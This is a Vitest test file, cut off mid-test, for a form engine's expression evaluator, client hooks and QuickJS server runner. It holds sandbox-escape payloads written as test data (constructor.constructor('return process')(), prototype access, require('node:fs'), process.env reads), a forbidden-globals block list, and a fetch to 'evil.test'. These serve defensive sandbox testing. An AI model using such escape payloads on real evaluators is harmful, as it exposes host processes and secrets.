import crypto from 'node:crypto';
import { describe, expect, it } from 'vitest';
import { createForm, deleteForm, kvGet, kvSet } from '@/db/queries';
import {
  SHOWCASE_BLOCKS,
  SHOWCASE_CLIENT_SCRIPT,
  SHOWCASE_FORM_SLUG,
  SHOWCASE_SERVER_SCRIPT,
} from '@/db/seed';
import type { Block, FormMeta } from '@/lib/types';
import {
  computeDerivedValues,
  evaluateExpression,
  evaluateVisibility,
  interpolateText,
  runClientHook,
  runClientHookAsync,
  runReplExpressionAsync,
} from '@/lib/engine';
import {
  computeWebhookSignature,
  createInMemoryKvAdapter,
  createKvAdapter,
  runBeforeLoadAsync,
  runServerActionAsync,
  runServerScript,
  runServerScriptAsync,
} from '@/lib/engine/server-runner';

const SHOWCASE_META: FormMeta = {
  id: 'form-showcase-1',
  slug: SHOWCASE_FORM_SLUG,
  title: 'Event Ticket & VAT Checkout',
  description: 'Showcase form',
};

describe('expression engine', () => {
  describe('evaluateExpression', () => {
    it('evaluates basic arithmetic, comparisons, and nested value lookups', () => {
      const res = evaluateExpression(
        '(values.qty * values.price * 1.21).toFixed(2)',
        { qty: 3, price: 100 }
      );
      expect(res).toEqual({ ok: true, value: '363.00' });

      const empty = evaluateExpression('   ', { a: 1 });
      expect(empty).toEqual({ ok: true, value: undefined });
    });

    it('does not allow expressions to mutate caller values', () => {
      const original = { items: [1, 2], count: 2 };
      const res = evaluateExpression(
        '(values.items.push(3), values.items.length)',
        original
      );
      expect(res.ok).toBe(true);
      expect(res.value).toBe(3);
      expect(original.items).toEqual([1, 2]);
    });

    it('shadows forbidden globals as undefined', () => {
      const forbidden = [
        'window',
        'document',
        'globalThis',
        'self',
        'localStorage',
        'sessionStorage',
        'fetch',
        'XMLHttpRequest',
        'WebSocket',
        'Function',
        'eval',
        'process',
        'require',
        'module',
        'exports',
        'importScripts',
        'navigator',
        'location',
        'alert',
        'confirm',
        'prompt',
        'setTimeout',
        'setInterval',
        'top',
        'parent',
        'frames',
        'opener',
        'cookie',
      ];

      for (const name of forbidden) {
        const res = evaluateExpression(`typeof ${name}`, {});
        expect(res, `expected ${name} to be undefined`).toEqual({
          ok: true,
          value: 'undefined',
        });
      }

      const fetchCall = evaluateExpression('fetch("https://example.com")', {});
      expect(fetchCall.ok).toBe(false);
      expect(fetchCall.error).toBeTruthy();

      const processEnv = evaluateExpression('process.env', {});
      expect(processEnv.ok).toBe(false);
      expect(processEnv.error).toBeTruthy();
    });

    it('rejects dangerous sandbox escape patterns before execution', () => {
      const escapeAttempts = [
        '({}).constructor.constructor("return process")()',
        'values.__proto__',
        'Object.prototype',
        'values["constructor"]',
        "values['constructor']",
        'Reflect.get(values, "a")',
        'new Proxy({}, {})',
        'import("node:fs")',
      ];

      for (const expr of escapeAttempts) {
        const res = evaluateExpression(expr, { a: 1 });
        expect(res.ok, `expected "${expr}" to be blocked`).toBe(false);
        expect(res.value).toBeUndefined();
        expect(res.error).toMatch(/Blocked unsafe|Disallowed|not a callable|Arrow functions|Cannot call method on undefined/i);
      }
    });

    it('catches syntax and runtime errors cleanly without throwing', () => {
      const syntaxErr = evaluateExpression('values.a + *', { a: 1 });
      expect(syntaxErr.ok).toBe(false);
      expect(syntaxErr.error).toBeTruthy();

      const runtimeErr = evaluateExpression('values.missing.deepProp', {});
      expect(runtimeErr.ok).toBe(false);
      expect(runtimeErr.error).toBeTruthy();
    });
  });

  describe('evaluateVisibility', () => {
    it('returns visible: true for empty or undefined visibleIf', () => {
      expect(evaluateVisibility(undefined, {})).toEqual({ visible: true });
      expect(evaluateVisibility('', {})).toEqual({ visible: true });
      expect(evaluateVisibility('   ', {})).toEqual({ visible: true });
    });

    it('evaluates showcase VAT field visibility condition', () => {
      const vatBlock = SHOWCASE_BLOCKS.find((b) => b.key === 'vatNumber');
      expect(vatBlock?.visibleIf).toBe('values.needInvoice === true');

      expect(evaluateVisibility(vatBlock?.visibleIf, {})).toEqual({
        visible: false,
      });
      expect(
        evaluateVisibility(vatBlock?.visibleIf, { needInvoice: false })
      ).toEqual({ visible: false });
      expect(
        evaluateVisibility(vatBlock?.visibleIf, { needInvoice: true })
      ).toEqual({ visible: true });
    });

    it('returns visible: false with error on invalid visibility expressions', () => {
      const res = evaluateVisibility('values.nested.flag === true', {});
      expect(res.visible).toBe(false);
      expect(res.error).toBeTruthy();
    });
  });

  describe('interpolateText', () => {
    it('interpolates showcase paragraph and computed placeholder templates', () => {
      const introBlock = SHOWCASE_BLOCKS.find((b) => b.key === 'intro');
      const totalBlock = SHOWCASE_BLOCKS.find((b) => b.key === 'totalWithVat');

      const introResult = interpolateText(introBlock!.label, {
        attendees: [{ name: 'Ada' }, { name: 'Grace' }],
      });
      expect(introResult.errors).toEqual([]);
      expect(introResult.text).toBe(
        'Register attendees for Pergunta Conf 2026. Currently registering 2 attendee(s) at €100 + 21% VAT each.'
      );

      const totalEmpty = interpolateText(totalBlock!.placeholder!, {});
      expect(totalEmpty).toEqual({ text: '€0.00', errors: [] });

      const totalFilled = interpolateText(totalBlock!.placeholder!, {
        totalWithVat: '242.00',
      });
      expect(totalFilled).toEqual({ text: '€242.00', errors: [] });
    });

    it('renders null and undefined as empty strings and records errors without throwing', () => {
      const nullish = interpolateText('Hello {{ values.missing }}!', {});
      expect(nullish).toEqual({ text: 'Hello !', errors: [] });

      const broken = interpolateText('Val: {{ values.a.b }} / {{ 1 + 1 }}', {});
      expect(broken.text).toBe('Val:  / 2');
      expect(broken.errors).toHaveLength(1);
    });
  });

  describe('computeDerivedValues', () => {
    it('computes showcase totalWithVat accurately and leaves caller state unmutated', () => {
      const inputValues = {
        attendees: [
          { name: 'Ada Lovelace', dietary: 'None' },
          { name: 'Alan Turing', dietary: 'Vegan' },
        ],
      };

      const derived = computeDerivedValues(SHOWCASE_BLOCKS, inputValues);
      expect(derived.errors).toEqual({});
      expect(derived.values.totalWithVat).toBe('242.00');
      expect(inputValues).not.toHaveProperty('totalWithVat');
    });

    it('evaluates chained computed blocks in order and captures per-field errors', () => {
      const blocks: Block[] = [
        {
          id: 'c1',
          key: 'subtotal',
          type: 'computed',
          label: 'Subtotal',
          expression: '(values.qty || 0) * 50',
        },
        {
          id: 'c2',
          key: 'total',
          type: 'computed',
          label: 'Total',
          expression: 'values.subtotal * 1.21',
        },
        {
          id: 'c3',
          key: 'broken',
          type: 'computed',
          label: 'Broken',
          expression: 'values.nonexistent.boom',
        },
      ];

      const res = computeDerivedValues(blocks, { qty: 2 });
      expect(res.values.subtotal).toBe(100);
      expect(res.values.total).toBe(121);
      expect(res.errors.broken).toBeTruthy();
      expect(Object.keys(res.errors)).toEqual(['broken']);
    });

    it('recursively computes derived values inside section blocks while keeping repeater children row-scoped', () => {
      const blocks: Block[] = [
        {
          id: 'sec-1',
          key: 'pricingSection',
          type: 'section',
          label: 'Pricing',
          children: [
            {
              id: 'sec-comp',
              key: 'netAmount',
              type: 'computed',
              label: 'Net',
              expression: '(values.seats || 0) * 100',
            },
            {
              id: 'sec-nested',
              key: 'nestedSection',
              type: 'section',
              label: 'Nested',
              children: [
                {
                  id: 'sec-comp-2',
                  key: 'grossAmount',
                  type: 'computed',
                  label: 'Gross',
                  expression: '(values.netAmount || 0) * 1.21',
                },
              ],
            },
          ],
        },
        {
          id: 'rep-1',
          key: 'rows',
          type: 'repeater',
          label: 'Rows',
          children: [
            {
              id: 'rep-comp',
              key: 'rowTotal',
              type: 'computed',
              label: 'Row Total',
              expression: '999',
            },
          ],
        },
      ];

      const res = computeDerivedValues(blocks, { seats: 4 });
      expect(res.errors).toEqual({});
      expect(res.values.netAmount).toBe(400);
      expect(res.values.grossAmount).toBe(484);
      // Repeater child computed block is NOT evaluated at top-level
      expect(res.values.rowTotal).toBeUndefined();
    });
  });
});

describe('client hook runner', () => {
  it('short-circuits cleanly on empty script', () => {
    const result = runClientHook('   ', 'onLoad', {
      values: { name: 'Ada' },
      errors: { name: null },
      optionsOverrides: { role: ['Admin'] },
    });

    expect(result).toEqual({
      values: { name: 'Ada' },
      errors: { name: null },
      optionsOverrides: { role: ['Admin'] },
      fieldOverrides: {},
      toasts: [],
      logs: [],
      durationMs: 0,
      blocked: false,
    });
  });

  it('supports onLoad, onChange, onBeforeSubmit, reactive form.values updates, setOptions, setError, and console capture', () => {
    const script = `
      const onLoad = (form) => {
        form.setValue('country', 'BE');
        if (form.values.country === 'BE') {
          form.setValue('currency', 'EUR');
        }
        form.setOptions('city', ['Brussels', { label: 'Antwerp', value: 'antwerp' }]);
        console.log('loaded', form.values.country);
      };

      let onChange = function(fieldKey, value, form) {
        console.warn('changed', fieldKey, value);
        if (fieldKey === 'coupon' && value === 'BAD') {
          form.setError('coupon', 'Invalid coupon');
        } else if (fieldKey === 'coupon') {
          form.setError('coupon', null);
        }
      };

      function onBeforeSubmit(form) {
        if (form.values.blockMe) {
          console.error('blocked explicitly');
          return false;
        }
        return true;
      }
    `;

    const loadRes = runClientHook(script, 'onLoad', { values: {} });
    expect(loadRes.error).toBeUndefined();
    expect(loadRes.blocked).toBe(false);
    expect(loadRes.values).toEqual({ country: 'BE', currency: 'EUR' });
    expect(loadRes.optionsOverrides.city).toEqual([
      'Brussels',
      { label: 'Antwerp', value: 'antwerp' },
    ]);
    expect(loadRes.logs).toHaveLength(1);
    expect(loadRes.logs[0]).toMatchObject({
      level: 'log',
      args: ['loaded', 'BE'],
      hook: 'onLoad',
    });
    expect(typeof loadRes.durationMs).toBe('number');
    expect(loadRes.durationMs).toBeGreaterThanOrEqual(0);

    const changeBad = runClientHook(script, 'onChange', {
      values: { coupon: 'BAD' },
      fieldKey: 'coupon',
      fieldValue: 'BAD',
    });
    expect(changeBad.errors.coupon).toBe('Invalid coupon');
    expect(changeBad.logs[0]).toMatchObject({
      level: 'warn',
      args: ['changed', 'coupon', 'BAD'],
      hook: 'onChange',
    });

    const blockedByReturnFalse = runClientHook(script, 'onBeforeSubmit', {
      values: { blockMe: true },
    });
    expect(blockedByReturnFalse.blocked).toBe(true);
    expect(blockedByReturnFalse.logs[0]).toMatchObject({
      level: 'error',
      args: ['blocked explicitly'],
      hook: 'onBeforeSubmit',
    });

    const blockedByExistingError = runClientHook(script, 'onBeforeSubmit', {
      values: { blockMe: false },
      errors: { coupon: 'Invalid coupon' },
    });
    expect(blockedByExistingError.blocked).toBe(true);

    const allowed = runClientHook(script, 'onBeforeSubmit', {
      values: { blockMe: false },
      errors: { coupon: null },
    });
    expect(allowed.blocked).toBe(false);
  });

  it('executes SHOWCASE_CLIENT_SCRIPT for initialization and EU VAT validation', () => {
    const loadRes = runClientHook(SHOWCASE_CLIENT_SCRIPT, 'onLoad', {
      values: {},
    });
    expect(loadRes.error).toBeUndefined();
    expect(loadRes.values.attendees).toEqual([{ name: '', dietary: 'None' }]);
    expect(loadRes.logs.some((l) => l.args.includes('[onLoad] Checkout initialized'))).toBe(true);

    // Invalid VAT sets error
    const invalidVat = runClientHook(SHOWCASE_CLIENT_SCRIPT, 'onChange', {
      values: { needInvoice: true, vatNumber: 'INVALID-VAT' },
      fieldKey: 'vatNumber',
      fieldValue: 'INVALID-VAT',
    });
    expect(invalidVat.errors.vatNumber).toMatch(/Invalid EU VAT format/i);

    // Valid VAT clears error
    const validVat = runClientHook(SHOWCASE_CLIENT_SCRIPT, 'onChange', {
      values: { needInvoice: true, vatNumber: 'BE0123456789' },
      errors: { vatNumber: 'Invalid EU VAT format (expected e.g. BE0123456789)' },
      fieldKey: 'vatNumber',
      fieldValue: 'BE0123456789',
    });
    expect(validVat.errors.vatNumber).toBeNull();

    // onBeforeSubmit blocks on missing attendee names
    const noNames = runClientHook(SHOWCASE_CLIENT_SCRIPT, 'onBeforeSubmit', {
      values: {
        attendees: [{ name: '   ', dietary: 'None' }],
        needInvoice: false,
      },
    });
    expect(noNames.blocked).toBe(true);
    expect(noNames.errors.attendees).toMatch(/at least one attendee/i);

    // onBeforeSubmit blocks on invalid VAT even with named attendee
    const badVatSubmit = runClientHook(SHOWCASE_CLIENT_SCRIPT, 'onBeforeSubmit', {
      values: {
        attendees: [{ name: 'Ada Lovelace', dietary: 'None' }],
        needInvoice: true,
        vatNumber: '123',
      },
    });
    expect(badVatSubmit.blocked).toBe(true);
    expect(badVatSubmit.errors.vatNumber).toMatch(/Invalid EU VAT format/i);

    // onBeforeSubmit passes with named attendee and valid VAT
    const validSubmit = runClientHook(SHOWCASE_CLIENT_SCRIPT, 'onBeforeSubmit', {
      values: {
        attendees: [{ name: 'Ada Lovelace', dietary: 'None' }],
        needInvoice: true,
        vatNumber: 'BE0123456789',
      },
    });
    expect(validSubmit.blocked).toBe(false);
    expect(validSubmit.errors.attendees).toBeNull();
    expect(validSubmit.errors.vatNumber).toBeNull();
  });

  it('blocks sandbox escapes and shadows forbidden globals in client hooks', () => {
    const inspectGlobals = `
      function onLoad(form) {
        form.setValue('types', {
          window: typeof window,
          document: typeof document,
          localStorage: typeof localStorage,
          fetch: typeof fetch,
          process: typeof process,
          require: typeof require,
          globalThis: typeof globalThis,
          eval: typeof eval,
          Function: typeof Function,
        });
      }
    `;
    const globalRes = runClientHook(inspectGlobals, 'onLoad', { values: {} });
    expect(globalRes.error).toBeUndefined();
    expect(globalRes.values.types).toEqual({
      window: 'undefined',
      document: 'undefined',
      localStorage: 'undefined',
      fetch: 'undefined',
      process: 'undefined',
      require: 'undefined',
      globalThis: 'undefined',
      eval: 'undefined',
      Function: 'undefined',
    });

    const escapeRes = runClientHook(
      `function onLoad(form) { return ({}).constructor.constructor('return process')(); }`,
      'onLoad',
      { values: {} }
    );
    expect(escapeRes.error).toMatch(/Blocked unsafe pattern/i);
    expect(escapeRes.logs.some((l) => l.level === 'error')).toBe(true);

    const fetchRes = runClientHook(
      `function onLoad() { fetch('https://evil.test'); }`,
      'onLoad',
      { values: {} }
    );
    expect(fetchRes.error).toBeTruthy();
    expect(fetchRes.logs.some((l) => l.level === 'error')).toBe(true);
  });

  it('catches syntax and runtime errors cleanly without throwing', () => {
    const syntaxRes = runClientHook('function onLoad( { broken', 'onLoad', {
      values: {},
    });
    expect(syntaxRes.error).toBeTruthy();
    expect(syntaxRes.logs.some((l) => l.level === 'error')).toBe(true);

    const runtimeRes = runClientHook(
      'function onChange() { throw new Error("boom in onChange"); }',
      'onChange',
      { values: {}, fieldKey: 'a', fieldValue: 1 }
    );
    expect(runtimeRes.error).toBe('boom in onChange');
    expect(runtimeRes.logs.some((l) => l.level === 'error')).toBe(true);
  });

  it('supports setHidden, setDisabled, setRequired, setLabel, setHint, setLoading, and toast', () => {
    const script = `
      function onChange(fieldKey, value, form) {
        form.setHidden('vatNumber', false);
        form.setDisabled('email', true);
        form.setRequired('vatNumber', true);
        form.setLabel('vatNumber', 'EU VAT ID');
        form.setHint('vatNumber', 'Format: BE0123456789');
        form.setLoading('vatNumber', true);
        form.toast('VAT field unlocked', 'success');
        form.toast('Default info toast');
      }
    `;

    const res = runClientHook(script, 'onChange', {
      values: { needInvoice: true },
      fieldOverrides: {
        vatNumber: { hidden: true },
      },
      fieldKey: 'needInvoice',
      fieldValue: true,
    });

    expect(res.error).toBeUndefined();
    expect(res.fieldOverrides.vatNumber).toEqual({
      hidden: false,
      required: true,
      label: 'EU VAT ID',
      hint: 'Format: BE0123456789',
      loading: true,
    });
    expect(res.fieldOverrides.email).toEqual({ disabled: true });
    expect(res.toasts).toHaveLength(2);
    expect(res.toasts[0]).toMatchObject({
      message: 'VAT field unlocked',
      tone: 'success',
    });
    expect(res.toasts[1]).toMatchObject({
      message: 'Default info toast',
      tone: 'info',
    });
  });

  it('supports async client hooks with sleep(), loading states, rejections, and timeout enforcement', async () => {
    const asyncScript = `
      async function onChange(fieldKey, value, form) {
        form.setLoading(fieldKey, true);
        await sleep(15);
        form.setValue('verified', true);
        form.setHint(fieldKey, 'Verified asynchronously');
        form.setLoading(fieldKey, false);
        form.toast('Done!', 'success');
        console.log('async done', fieldKey);
      }
    `;

    const okRes = await runClientHookAsync(asyncScript, 'onChange', {
      values: { vatNumber: 'BE0123456789' },
      fieldKey: 'vatNumber',
      fieldValue: 'BE0123456789',
    });
    expect(okRes.error).toBeUndefined();
    expect(okRes.values.verified).toBe(true);
    expect(okRes.fieldOverrides.vatNumber).toEqual({
      loading: false,
      hint: 'Verified asynchronously',
    });
    expect(okRes.toasts[0]).toMatchObject({ message: 'Done!', tone: 'success' });
    expect(okRes.logs[0]).toMatchObject({ level: 'log', args: ['async done', 'vatNumber'] });

    const rejectedRes = await runClientHookAsync(
      `async function onBeforeSubmit() { await sleep(5); throw new Error('async rejection'); }`,
      'onBeforeSubmit',
      { values: {} }
    );
    expect(rejectedRes.error).toBe('async rejection');
    expect(rejectedRes.blocked).toBe(true);

    const timedOutRes = await runClientHookAsync(
      `async function onLoad(form) { await sleep(500); form.setValue('tooLate', true); }`,
      'onLoad',
      { values: {} },
      { timeoutMs: 40 }
    );
    expect(timedOutRes.error).toMatch(/timed out/i);
    expect(timedOutRes.values.tooLate).toBeUndefined();
  });

  it('supports form.callAction with live onProgress flush, actionCalls logging, try/catch errors, and sync rejection', async () => {
    const progressSnapshots: Array<{
      loading?: boolean;
      hint?: string | null;
      city?: unknown;
    }> = [];

    const script = `
      async function onChange(fieldKey, value, form) {
        if (fieldKey !== 'postalCode') return;
        form.setLoading('postalCode', true);
        form.setHint('postalCode', 'Looking up...');
        try {
          const data = await form.callAction('lookupPostalCode', {
            postalCode: value,
            country: form.values.country || 'us',
          });
          form.setValue('city', data.city);
          form.setHint('postalCode', 'Matched ' + data.city);
        } catch (err) {
          form.setError('postalCode', err.message);
          form.setHint('postalCode', null);
        } finally {
          form.setLoading('postalCode', false);
        }
      }
    `;

    // 1. Successful callAction flushes onProgress while in flight
    const okRes = await runClientHookAsync(script, 'onChange', {
      values: { country: 'us', postalCode: '90210' },
      fieldKey: 'postalCode',
      fieldValue: '90210',
      onProgress: (partial) => {
        progressSnapshots.push({
          loading: partial.fieldOverrides.postalCode?.loading,
          hint: partial.fieldOverrides.postalCode?.hint,
          city: partial.values.city,
        });
      },
      callAction: async (name, params) => {
        expect(name).toBe('lookupPostalCode');
        expect(params).toEqual({ postalCode: '90210', country: 'us' });
        // onProgress should already have fired before awaiting callAction
        expect(progressSnapshots).toHaveLength(1);
        expect(progressSnapshots[0]).toEqual({
          loading: true,
          hint: 'Looking up...',
          city: undefined,
        });
        return {
          ok: true,
          data: { city: 'Beverly Hills', state: 'California' },
          durationMs: 12,
          outboundRequests: [
            {
              method: 'GET',
              url: 'https://api.zippopotam.us/us/90210',
              status: 200,
              ok: true,
              durationMs: 10,
            },
          ],
        };
      },
    });

    expect(okRes.error).toBeUndefined();
    expect(okRes.values.city).toBe('Beverly Hills');
    expect(okRes.fieldOverrides.postalCode).toEqual({
      loading: false,
      hint: 'Matched Beverly Hills',
    });
    expect(okRes.actionCalls).toHaveLength(1);
    expect(okRes.actionCalls?.[0]).toMatchObject({
      action: 'lookupPostalCode',
      ok: true,
      durationMs: 12,
    });
    expect(okRes.actionCalls?.[0]?.outboundRequests).toHaveLength(1);

    // 2. Failed action (!res.ok) throws inside hook so try/catch handles it cleanly
    const failedRes = await runClientHookAsync(script, 'onChange', {
      values: { country: 'us', postalCode: '00000' },
      fieldKey: 'postalCode',
      fieldValue: '00000',
      callAction: async () => ({
        ok: false,
        data: null,
        durationMs: 8,
        error: 'Postal code not found',
      }),
    });

    expect(failedRes.error).toBeUndefined();
    expect(failedRes.errors.postalCode).toBe('Postal code not found');
    expect(failedRes.fieldOverrides.postalCode?.loading).toBe(false);
    expect(failedRes.actionCalls).toHaveLength(1);
    expect(failedRes.actionCalls?.[0]).toMatchObject({
      action: 'lookupPostalCode',
      ok: false,
      error: 'Postal code not found',
    });

    // 3. Missing ctx.callAction rejects cleanly
    const unavailableRes = await runClientHookAsync(
      `async function onLoad(form) { await form.callAction('loadCountries'); }`,
      'onLoad',
      { values: {} }
    );
    expect(unavailableRes.error).toBe(
      'form.callAction() is unavailable in this environment'
    );

    // 4. Synchronous runClientHook rejects form.callAction
    const syncRes = runClientHook(
      `function onLoad(form) { form.callAction('loadCountries'); }`,
      'onLoad',
      { values: {} }
    );
    expect(syncRes.error).toContain('form.callAction() requires an async hook');
  });

  it('supports onBlur, onDebouncedChange, onStepChange, UI commands (focus/scrollTo/goToPage), and callAction options', async () => {
    const script = `
      function onBlur(fieldKey, value, form) {
        if (fieldKey === 'email' && !String(value || '').includes('@')) {
          form.setError('email', 'Bad email');
          form.focus('email');
        }
      }

      async function onDebouncedChange(fieldKey, value, form) {
        if (fieldKey === 'query') {
          const items = await form.callAction(
            'search',
            { q: value },
            { debounceMs: 250, cacheTtlMs: 10000 }
          );
          form.setOptions('result', items);
        }
      }

      function onStepChange(fromStep, toStep, form) {
        if (fromStep === 0 && toStep === 1 && !form.values.email) {
          form.setError('email', 'Required');
          form.scrollTo('email');
          form.goToPage(0);
          return false;
        }
        return true;
      }
    `;

    const blurRes = runClientHook(script, 'onBlur', {
      values: { email: 'not-an-email' },
      fieldKey: 'email',
      fieldValue: 'not-an-email',
    });
    expect(blurRes.error).toBeUndefined();
    expect(blurRes.errors.email).toBe('Bad email');
    expect(blurRes.uiCommands).toEqual([{ type: 'focus', key: 'email' }]);

    let capturedOptions: unknown;
    const debouncedRes = await runClientHookAsync(script, 'onDebouncedChange', {
      values: { query: 'bru' },
      fieldKey: 'query',
      fieldValue: 'bru',
      callAction: async (_name, _params, opts) => {
        capturedOptions = opts;
        return { ok: true, data: ['Brussels', 'Bruges'], durationMs: 5 };
      },
    });
    expect(debouncedRes.error).toBeUndefined();
    expect(capturedOptions).toEqual({ debounceMs: 250, cacheTtlMs: 10000 });
    expect(debouncedRes.optionsOverrides.result).toEqual(['Brussels', 'Bruges']);

    const blockedStep = runClientHook(script, 'onStepChange', {
      values: { email: '' },
      fromStep: 0,
      toStep: 1,
    });
    expect(blockedStep.blocked).toBe(true);
    expect(blockedStep.uiCommands).toEqual([
      { type: 'scrollTo', key: 'email' },
      { type: 'goToPage', page: 0 },
    ]);

    const allowedStep = runClientHook(script, 'onStepChange', {
      values: { email: 'ada@example.com' },
      fromStep: 0,
      toStep: 1,
    });
    expect(allowedStep.blocked).toBe(false);
  });

  it('runReplExpressionAsync evaluates expressions, statement blocks, async callAction, and enforces sandbox', async () => {
    const exprRes = await runReplExpressionAsync('values.qty * 100', {
      values: { qty: 3 },
    });
    expect(exprRes.error).toBeUndefined();
    expect(exprRes.result).toBe(300);

    const stmtRes = await runReplExpressionAsync(
      `const next = (form.values.qty || 0) + 2;
       form.setValue('qty', next);
       form.focus('qty');
       console.log('updated qty', next);
       return { qty: next };`,
      { values: { qty: 3 } }
    );
    expect(stmtRes.error).toBeUndefined();
    expect(stmtRes.result).toEqual({ qty: 5 });
    expect(stmtRes.values.qty).toBe(5);
    expect(stmtRes.uiCommands).toEqual([{ type: 'focus', key: 'qty' }]);
    expect(stmtRes.logs[0]).toMatchObject({ hook: 'repl', args: ['updated qty', 5] });

    const actionRepl = await runReplExpressionAsync(
      `await form.callAction('ping', { n: 7 })`,
      {
        values: {},
        callAction: async (name, params) => ({
          ok: true,
          data: `${name}:${params?.n}`,
          durationMs: 3,
        }),
      }
    );
    expect(actionRepl.error).toBeUndefined();
    expect(actionRepl.result).toBe('ping:7');
    expect(actionRepl.actionCalls).toHaveLength(1);

    const blockedRepl = await runReplExpressionAsync(
      `({}).constructor.constructor('return process')()`,
      { values: {} }
    );
    expect(blockedRepl.error).toMatch(/Blocked unsafe pattern/i);
  });
});

describe('server script runner (QuickJS WASM)', () => {
  it('returns default output when script is empty', async () => {
    const res = await runServerScript('', {
      values: { name: 'Ada' },
      formMeta: SHOWCASE_META,
    });
    expect(res).toMatchObject({
      ok: true,
      output: { message: 'Thank you for your submission!' },
      logs: [],
      durationMs: 0,
    });
  });

  it('executes SHOWCASE_SERVER_SCRIPT deterministically with exact 21% VAT totals', async () => {
    const input = {
      values: {
        contactName: 'Ada Lovelace',
        email: 'ada@example.com',
        attendees: [
          { name: 'Ada Lovelace', dietary: 'None' },
          { name: 'Grace Hopper', dietary: 'Vegetarian' },
          { name: 'Katherine Johnson', dietary: 'Vegan' },
        ],
        needInvoice: true,
        vatNumber: ' be0123456789 ',
      },
      formMeta: SHOWCASE_META,
    };

    const first = await runServerScript(SHOWCASE_SERVER_SCRIPT, input);
    const second = await runServerScript(SHOWCASE_SERVER_SCRIPT, input);

    expect(first.ok).toBe(true);
    expect(first.error).toBeUndefined();
    expect(first.output).toMatchObject({
      message: 'Registration confirmed!',
      attendeeCount: 3,
      subtotal: 300,
      vatAmount: 63,
      total: 363,
      vatIncluded: true,
      vatNumber: 'BE0123456789',
      event: 'Event Ticket & VAT Checkout',
    });
    expect(first.output?.referenceCode).toMatch(/^PG-[0-9A-F]{8}$/);
    expect(first.output?.referenceCode).toBe(second.output?.referenceCode);
    expect(first.logs).toHaveLength(1);
    expect(first.logs[0]).toMatchObject({
      level: 'log',
      hook: 'onSubmit',
    });
    expect(first.durationMs).toBeGreaterThanOrEqual(0);
  });

  it('isolates VM from process, process.env, require, fs, Buffer, global, globalThis, fetch, timers, and constructor escapes', async () => {
    const probeScript = `
      function onSubmit() {
        return {
          process: typeof process,
          require: typeof require,
          fs: typeof fs,
          global: typeof global,
          globalThis: typeof globalThis,
          Buffer: typeof Buffer,
          fetch: typeof fetch,
          setTimeout: typeof setTimeout,
          setInterval: typeof setInterval,
          Function: typeof Function,
          eval: typeof eval,
        };
      }
    `;
    const probeRes = await runServerScript(probeScript, {
      values: {},
      formMeta: SHOWCASE_META,
    });
    expect(probeRes.ok).toBe(true);
    expect(probeRes.output).toEqual({
      process: 'undefined',
      require: 'undefined',
      fs: 'undefined',
      global: 'undefined',
      globalThis: 'undefined',
      Buffer: 'undefined',
      fetch: 'undefined',
      setTimeout: 'undefined',
      setInterval: 'undefined',
      Function: 'undefined',
      eval: 'undefined',
    });

    const envAttempt = await runServerScript(
      `function onSubmit() { return { secret: process.env.PATH }; }`,
      { values: {}, formMeta: SHOWCASE_META }
    );
    expect(envAttempt.ok).toBe(false);
    expect(envAttempt.output).toBeNull();
    expect(envAttempt.error).toBeTruthy();

    const requireAttempt = await runServerScript(
      `function onSubmit() { const fsMod = require('node:fs'); return { files: fsMod.readdirSync('.') }; }`,
      { values: {}, formMeta: SHOWCASE_META }
    );
    expect(requireAttempt.ok).toBe(false);
    expect(requireAttempt.output).toBeNull();

    const escapeAttempt = await runServerScript(
      `function onSubmit() { return this.constructor.constructor('return process')().env; }`,
      { values: {}, formMeta: SHOWCASE_META }
    );
    expect(escapeAttempt.ok).toBe(false);
    expect(escapeAttempt.output).toBeNull();
    expect(escapeAttempt.error).toMatch(/Blocked unsafe pattern/i);
  });

  it('aborts infinite loops cleanly with a timeout error', async () => {
    const res = await runServerScript(
      `function onSubmit() { while (true) {} }`,
      { values: {}, formMeta: SHOWCASE_META },
      { timeoutMs: 100 }
    );
    expect(res.ok).toBe(false);
    expect(res.output).toBeNull();
    expect(res.error).toMatch(/timed out/i);
    expect(res.durationMs).toBeGreaterThanOrEqual(50);
  });

  it('handles syntax errors, runtime errors, missing onSubmit, and non-object return values cleanly', async () => {
    const syntaxRes = await runServerScript(
      `function onSubmit( { invalid`,
      { values: {}, formMeta: SHOWCASE_META }
    );
    expect(syntaxRes.ok).toBe(false);
    expect(syntaxRes.output).toBeNull();
    expect(syntaxRes.error).toBeTruthy();

    const runtimeRes = await runServerScript(
      `function onSubmit() { throw new Error('server exploded'); }`,
      { values: {}, formMeta: SHOWCASE_META }
    );
    expect(runtimeRes.ok).toBe(false);
    expect(runtimeRes.output).toBeNull();
    expect(runtimeRes.error).toBe('server exploded');

    const missingFn = await runServerScript(
      `const x = 42;`,
      { values: {}, formMeta: SHOWCASE_META }
    );
    expect(missingFn.ok).toBe(false);
    expect(missingFn.error).toMatch(/onSubmit/i);

    const primitiveRes = await runServerScript(
      `const onSubmit = () => 'confirmed-42';`,
      { values: {}, formMeta: SHOWCASE_META }
    );
    expect(primitiveRes.ok).toBe(true);
    expect(primitiveRes.output).toEqual({ result: 'confirmed-42' });

    const arrayRes = await runServerScript(
      `function onSubmit() { return [1, 2, 3]; }`,
      { values: {}, formMeta: SHOWCASE_META }
    );
    expect(arrayRes.ok).toBe(true);
    expect(arrayRes.output).toEqual({ result: [1, 2, 3] });
  });

  it('runServerScriptAsync exposes frozen ctx.secrets and allowlisted ctx.fetch with outbound request logs', async () => {
    const calls: Array<{ url: string; method?: string; auth?: string }> = [];
    const mockFetch: typeof fetch = async (input, init) => {
      const url = typeof input === 'string' ? input : input.toString();
      const headers = (init?.headers ?? {}) as Record<string, string>;
      calls.push({ url, method: init?.method, auth: headers.Authorization });
      return new Response(JSON.stringify({ accepted: true, remoteId: 'rmt-42' }), {
        status: 201,
        statusText: 'Created',
        headers: { 'Content-Type': 'application/json' },
      });
    };

    const script = `
      async function onSubmit({ values, formMeta, ctx }) {
        let frozen = false;
        try {
          ctx.secrets.API_KEY = 'hacked';
        } catch {
          frozen = true;
        }
        const res = await ctx.fetch('https://hooks.acme.example/events', {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            Authorization: 'Bearer ' + ctx.secrets.API_KEY,
          },
          body: JSON.stringify({ slug: formMeta.slug, email: values.email }),
        });
        const data = await res.json();
        return { frozen, status: res.status, ok: res.ok, remoteId: data.remoteId };
      }
    `;

    const res = await runServerScriptAsync(
      script,
      {
        values: { email: 'ada@pergunta.dev' },
        formMeta: SHOWCASE_META,
        scriptConfig: {
          allowedDomains: ['*.acme.example'],
          secrets: { API_KEY: 'secret-token-123' },
        },
      },
      { fetchImpl: mockFetch }
    );

    expect(res.ok).toBe(true);
    expect(res.output).toEqual({
